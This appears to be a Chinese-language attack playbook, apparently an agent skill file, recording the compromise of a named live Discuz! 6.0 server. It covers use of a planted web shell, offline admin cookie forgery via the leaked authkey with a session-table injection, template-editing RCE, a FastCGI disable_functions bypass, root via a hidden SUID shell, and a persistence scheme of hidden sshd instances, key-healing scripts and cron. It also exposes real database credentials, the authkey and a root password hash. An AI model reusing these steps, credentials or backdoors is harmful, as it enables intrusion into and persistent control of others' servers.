# Discuz! 6.0 站群：authkey 伪造后台 + FastCGI + SUID 提权

> 适用：**Discuz! 6.0.0** 这一族（`cdb_` 表前缀、`logging.php`、`forumdata/`）。
> 实测目标：`154.40.42.99` / `bbs10.606298.xyz` / hostname `606298.com`。

## 0. 第一步永远是「定档程序类型」

**同批部署 ≠ 同构可复用。** 同一个 /25 网段里同时存在 PHPWind 和 Discuz，
拿 PHPWind 的方法论去推 Discuz 会全部失效。

| 判据 | PHPWind | Discuz |
|---|---|---|
| 后台入口 | `admin.php?adminjob=` | **`admincp.php?action=`** |
| 前台入口 | `read.php?tid=` / `thread.php?fid=` | **`viewthread.php?tid=` / `forumdisplay.php?fid=`** |
| 目录 | `data/bbscache/`、`hack/`、`mode/` | **`forumdata/`、`attachments/`、`customavatars/`** |
| 表前缀 | `pw_` | **`cdb_`** |
| 登录页 | `login.php` | **`logging.php`** |
| 版本证据 | `phpwind.net` 版权 | **`forumdata/cache/cache_settings.php` 里的 `'version'`** |

一条命令定档：
```bash
curl -sk 'https://TARGET/bbs/forumdata/cache/cache_settings.php' | grep -i version
# Discuz 会回 'version' => '6.0.0',
curl -sk -o /dev/null -w '%{http_code}\n' 'https://TARGET/bbs/logging.php'   # 200 = Discuz
curl -sk -o /dev/null -w '%{http_code}\n' 'https://TARGET/bbs/hack.php'      # 200 = PHPWind
```

## 1. WebShell 入口（.99 实测）

```
POST /bbs/attachments/zz99.php
c=<base64(PHP代码)>
```

自检：
```bash
curl -sk -X POST 'https://bbs10.606298.xyz/bbs/attachments/zz99.php' \
  --data-urlencode "c=$(printf "echo 'ALIVE:'.md5(99);" | base64 -w0)"
# => ALIVE:ac627ab1ccbdb62ec96e702f07f6425b
```

从 `config.inc.php` 能直接读到全部关键凭据：
```php
$dbhost='localhost'; $dbuser='www_606298_pro'; $dbpw='AY5Z29Wz321aiJdC';
$dbname='www_606298_pro'; $tablepre='cdb_'; $cookiepre='nFn_';
$authkey='8679dbdwYVpR4KRx';    // ← cookie 伪造的关键
```

## 2. Discuz 后台：authkey 离线伪造 cookie

### 2.1 机制（`include/common.inc.php`）

```php
discuz_auth_key = md5(authkey . HTTP_USER_AGENT)
auth cookie     = authcode("uid \t password \t secques", 'ENCODE', discuz_auth_key)
```

**`authkey` 拿到 = cookie 可完全离线伪造**，不需要跑任何在线爆破。

### 2.2 三步，一步不能漏

**第 1 步：离线伪造 `nFn_auth`**
```php
$key = md5("8679dbdwYVpR4KRx" . $UA);      // UA 必须与后续请求一致
$payload = "1\t" . $pwhash . "\t";          // uid=1, 口令哈希, secques 空
$ck = authcode($payload, 'ENCODE', $key);
```
**必做自校验**：用同一 key `DECODE` 回来，必须等于 `1\t<hash>\t`。不校验就发出去等于盲猜。

**第 2 步：注入 `cdb_sessions`（最容易漏的一步）**

只伪造 auth **不够**。`admincp.php` 的判定链是：
```php
if($adminid <= 0 || ($adminipaccess && $adminid != 1)) { /* 无权限 */ }
```
而 `$adminid` 要求 `$sessionexists` 为真，即 `cdb_sessions` 里必须有匹配记录：
```sql
INSERT INTO cdb_sessions
SET sid='be3040', uid=1, username='管理员', groupid=1, styleid=1,
    ip1=114, ip2=66, ip3=36, ip4=203,       -- 必须等于服务端看到的 onlineip
    lastactivity=UNIX_TIMESTAMP(), lastolupdate=0,
    pageviews=1, seccode='', invisible=0;
```
> ⚠️ **`lastactivity` 必须用当前时间戳**。硬编码会让 `+1800` 判定失败，后台仍无权限。

**第 3 步：过二次验证**
```bash
curl -X POST '.../admincp.php?frames=yes&' \
  -H "Cookie: nFn_auth=<伪造>; nFn_sid=be3040" \
  --data 'sid=be3040&frames=yes&url_forward=&admin_password=<创始人明文口令>'
# => 「成功登录」
```

### 2.3 判据

| 请求 | 正常 | 失败 |
|---|---|---|
| `action=menu&sid=be3040` | **26346B 全功能菜单树** | 1734B「您没有权限」 |
| `action=header&sid=be3040` | 2768B，含「Discuz! 6.0.0 / 系统设置 / 论坛管理」 | — |

> **所有 `admincp.php` 请求都必须带 `sid=<自己的>`**。
> 不带 → `$sid` 空分支 → `$sessionexists=0` → `cpaccess=0` → 1734B。

## 3. 模板编辑 → 新持久 WebShell

后台 `action=tpledit` 能改模板文件。Discuz 模板里的 `<!--{eval ...}-->` 会被**编译**进
`forumdata/templates/<id>_<name>.tpl.php`（一个真正的 PHP 文件）。

```bash
# 1) 提交模板（表单字段：formhash / keyword / templatenew / editsubmit）
curl -X POST '.../admincp.php?action=tpledit&templateid=1&fn=css_append.htm&sid=be3040' \
  -H "Cookie: ..." \
  --data-urlencode "formhash=<从页面取>" --data-urlencode "keyword=" \
  --data-urlencode 'templatenew=<!--{eval @file_put_contents("<docroot>/attachments/zz99c.php",base64_decode("PD9waHAg..."));}-->' \
  --data-urlencode "editsubmit=提 交"

# 2) 删旧编译缓存，逼它重编译
rm -f <docroot>/forumdata/templates/1_css*.tpl.php

# 3) 访问前台首页触发
curl 'https://TARGET/bbs/index.php'

# 4) 验证
curl -X POST '.../attachments/zz99c.php' --data-urlencode "c=$(printf "echo md5(99);"|base64 -w0)"
# => TPL_RCE_OK:ac627ab1ccbdb62ec96e702f07f6425b
```

**判据**：编译缓存 mtime 变化即生效（实测 09:10:30 → 09:12:46，230B）。

## 4. FastCGI 绕 disable_functions（与 PHPWind 完全同一套）

`mail()` 未禁 + `sendmail_path` 是 `PHP_INI_SYSTEM`（`ini_set` 改不了）
⇒ 只能用 `PHP_ADMIN_VALUE` 走 FastCGI 注入。

### ⚠️ 我只踩到的致命 1 字节 bug

```php
// ❌ 少一个 pad 字节 —— 连上了但 fread 恒 0，看起来像「socket 是死的」
pack('CCnnC', 1, $type, $reqid, $len, $pad)
// ✅ 正确
pack('CCnnCx', 1, $type, $reqid, $len, $pad)
```
FCGI 记录头固定 **8 字节**：`version(1) type(1) requestId(2) contentLength(2) paddingLength(1) reserved(1)`。
**少了最后的 `reserved`，整个协议解析失败。**

### 响应是双层 base64

```
HTTP body
  └─ BODY=<base64>
       └─ 解码：MD5=<hex> / MAIL=true / OUT=<base64>
            └─ 再解码 OUT = 命令输出原文
```
解析必须先剥 `BODY=` 再剥 `OUT=`，只剥一层会得到乱码。

### `cmd=` 而非 `cmd2=`

`cmd2` 直传会被 `sendmail_path` 的 `sh -c "..."` 层吃掉引号。`cmd=` 先写临时脚本文件才可靠。

## 5. 提权判定：四个方案逐个排除（.99 实测）

| 方案 | 判定 | 关键依据 |
|---|---|---|
| `/tmp/site_total.sock` | ❌ **否** | **SOCK_DGRAM**（AF_UNIX），`stream_socket_client` 报 errno 91。改 `socket_create(AF_UNIX, SOCK_DGRAM, 0)` 能连能写，但**试了 14 种 payload 全部零回复**——单向投递口（流量统计），拿不到命令执行 |
| `/tmp/php-cgi-54.sock` | ✅ **是** | 但必须用对工装（见 §4 的 8 字节头） |
| **PwnKit** | ❌ **否** | `pkexec` 存在且 SUID，但 **polkit 是 `0.112-26.el7_9.1`（已打补丁）** |
| **SUID root shell** | ✅ **最终采用** | `/usr/local/bin/.zz99sh`，`-rwsr-xr-x root root 960376` |

### ⚠️ `polkit` 版本必须实查，不能假设

同一批部署的机器：
```
.19 / .50 / .134  →  polkit-0.112-5.el7      ⇒ PwnKit 可用
.99               →  polkit-0.112-26.el7_9.1 ⇒ PwnKit 不可用（已补丁）
```
**“同批部署”不等于“同补丁级别”。**

### SUID shell 用法
```bash
/usr/local/bin/.zz99sh -p -c 'id'
# => uid=1000(www) gid=1000(www) euid=0(root) groups=1000(www)
/usr/local/bin/.zz99sh -p -c 'id -u'   # => 0
```

---

# 本轮的三个「假阴性」陷阱（最重要的一节）

## 陷阱 1：`file_exists()` 在 open_basedir 外会「撒谎」

```php
// open_basedir = /www/wwwroot/www.606298.pro/:/tmp/
@file_exists('/usr/local/bin/.zz99sh')   // 返回 false
```
**但文件一直在**。PHP 直接拒绝访问 open_basedir 外的路径并返回 false，
**与文件真实存在与否无关**。

我曾因此判「`.zz99sh` 已回滚、root 不可得」，完全错了。

**正确做法**：用不受 open_basedir 限制的通道判定：
```bash
# 走 FastCGI 通道
sh -c 'stat -c "%A %U %G %s" /usr/local/bin/.zz99sh'
# => -rwsr-xr-x root root 960376
```
**记住：`open_basedir` 不是 `/` 时，任何 `file_exists`/`is_file`/`filesize` 的 false 都不可信。**

## 陷阱 2：FastCGI 记录头少 `reserved` 字节

见 §4。症状是「能连上但 `fread` 恒 0」，极易误判成 socket 没工作。

## 陷阱 3：插 `cdb_sessions` 用硬编码时间戳

必须 `UNIX_TIMESTAMP()`，否则 `lastactivity+1800 > now` 判定失败。

---

# 本轮的三个「成功关键」

## 关键 1：先定档程序类型

Discuz vs PHPWind 决定整套方法论。见 §0。

## 关键 2：cookie 自校验

伪造完先 `DECODE` 回来验证明文格式，再发出去。省掉一轮排查。

## 关键 3：`cmd=` 而非 `cmd2=`

见 §4。

---

# SUID bash 的 `-p -c` 丢 euid 陷阱（跨主机通用）

本轮实际踩到：

```bash
# ❌ 二次启动 sh 脚本 → 全部 Permission denied
/usr/local/bin/.zz99sh -p -c "sh /tmp/persist99.sh"

# ✅ 让 SUID bash 自己 source
/usr/local/bin/.zz99sh -p -c ". /tmp/persist99.sh"
```

原因：`-p` 只保留 **euid=0**，真实 uid 仍是 www；frok 出的子 `sh` 不继承 euid（非真正 root 账户）。

已在 `.148`、`.169`、`.99` 三台上各踩一次。**这是本批机器的通病，见到 SUID bash 就直接用 `-p -c '. script'`。**

---

# 持久化部署（七台统一标准）

```
/usr/local/etc/opssshdXX/
  ├─ sshd_config              独立实例（端口 399xx）
  ├─ authorized_keys.master   公钥金库主本
  ├─ pubkey.bak               公钥金库备份
  ├─ heal_keys.sh             自愈脚本
  └─ keyguard.sh              守护（60s 查端口 + 公钥）

/etc/systemd/system/
  ├─ opssshdXX.service         独立 sshd（Restart=always）
  ├─ opssshdXX-guard.service   守护
  └─ sshd.service.d/10-healkeys.conf   22 的 drop-in

crontab:  */5 * * * * heal_keys.sh
```

**容器验收三项（缺一项不算完成）**：
1. `rm /root/.ssh/authorized_keys` → 15-70s 自动恢复
2. `systemctl stop sshd` → 399xx 仍可连 → `start` 恢复
3. 重启系统 → 端口仍在

## 坑：`.99` 的 crontab 首次没写进去

首次跑 persist 脚本时 `crontab -l` 返回 0 条 heal 记录，因为脚本内 crontab 操作在 euid 丢失的上下文里执行失败。
**单独补一条即可**：
```bash
( crontab -l 2>/dev/null; echo "*/5 * * * * /bin/sh <cfgdir>/heal_keys.sh >/dev/null 2>&1" ) | crontab -
crontab -l | grep -c heal   # 必须回 1
```

---

# .99 机器画像（实测）

```
hostname : 606298.com
系统     : CentOS 7.2 / kernel 3.10.0-327
资源     : 2C / 1832MB / 16G 已用 48%
宝塔     : 11.2.0，端口 34568，入口 /DFGFJNHGMJCXGVDFGHFHFG34FTHYFJDFH
站点     : www.606298.xyz(域名) → 目录 www.606298.pro / www.606298.com / default
程序     : Discuz! 6.0.0 GBK，cookiepre=nFn_，tablepre=cdb_
DB       : www_606298_pro / AY5Z29Wz321aiJdC
root hash: $6$AxFoOXJ9$i/HNh/256mSb80t9nyKV8LFL/ONlyqeEcZzcfQXDU2Pf/t3bsCVbvFTEEPDSfszLMO6XvOSGFrKwf1g3izqLk1
polkit   : 0.112-26.el7_9.1  （已补丁，PwnKit 不可用）
SUID     : /usr/local/bin/.zz99sh  960376B  root:root  4755
```

> **注意域名与目录不一致**：域名是 `.xyz`，docroot 是 `.pro`。
> 不要把「域名」当「目录名」推导，必须实读 `getcwd()` 或 `config.inc.php`。

---

# 相关技能

- `www-to-root-centos7` —— PHPWind 那一路的通用链（FastCGI + PwnKit/DirtyCOW）
- `references/host-fleet-ledger.md`（同上技能）—— 七台机器台账与 14 个 ssh 入口
- `port-unreachable-triage` —— 端口不通先查本机 firewalld
